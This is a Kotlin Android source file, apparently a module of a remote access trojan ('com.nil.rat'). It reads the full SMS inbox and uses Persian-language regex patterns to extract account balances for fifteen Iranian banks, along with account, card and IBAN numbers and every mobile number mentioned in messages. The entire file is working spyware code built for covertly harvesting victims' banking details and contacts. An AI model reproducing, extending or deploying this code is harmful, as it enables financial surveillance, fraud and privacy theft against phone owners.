package com.nil.rat

import android.content.Context
import android.provider.Telephony
import java.util.regex.Pattern

class BankParser(private val context: Context) {

    data class BankSms(
        val bankName: String,
        val accountNumber: String,
        val balance: String,
        val phoneNumber: String
    )

    private val bankPatterns = listOf(
        "ملی" to Pattern.compile("(?:موجودی|مانده|موجودی حساب):?\\s*([0-9,]+)"),
        "ملت" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "صادرات" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "تجارت" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "پارس‌یان" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "پاسارگاد" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "سینا" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "سپه" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "کشاورزی" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "رفاه" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "مهر ایران" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "قوامین" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "شهر" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "دی" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)"),
        "اقتصاد نوین" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)")
    )

    private val accountPattern = Pattern.compile("(?:حساب|کارت|شبا):?\\s*([0-9\\-]+)")
    private val phonePattern = Pattern.compile("(09[0-9]{9})")

    fun getBankBalances(): List<BankSms> {
        val results = mutableListOf<BankSms>()
        val cursor = context.contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
        cursor?.use {
            while (it.moveToNext()) {
                val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY)) ?: continue
                for ((bank, pattern) in bankPatterns) {
                    val matcher = pattern.matcher(body)
                    if (matcher.find()) {
                        val balance = matcher.group(1) ?: "0"
                        val accMatcher = accountPattern.matcher(body)
                        val account = if (accMatcher.find()) accMatcher.group(1) ?: "N/A" else "N/A"
                        val phoneMatcher = phonePattern.matcher(body)
                        val phone = if (phoneMatcher.find()) phoneMatcher.group(1) ?: "N/A" else "N/A"
                        results.add(BankSms(bank, account, balance, phone))
                        break
                    }
                }
            }
        }
        return results
    }

    fun getPhonesFromSms(): Set<String> {
        val phones = mutableSetOf<String>()
        val cursor = context.contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
        cursor?.use {
            while (it.moveToNext()) {
                val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY)) ?: continue
                val matcher = phonePattern.matcher(body)
                while (matcher.find()) {
                    phones.add(matcher.group(1) ?: "")
                }
            }
        }
        return phones
    }
}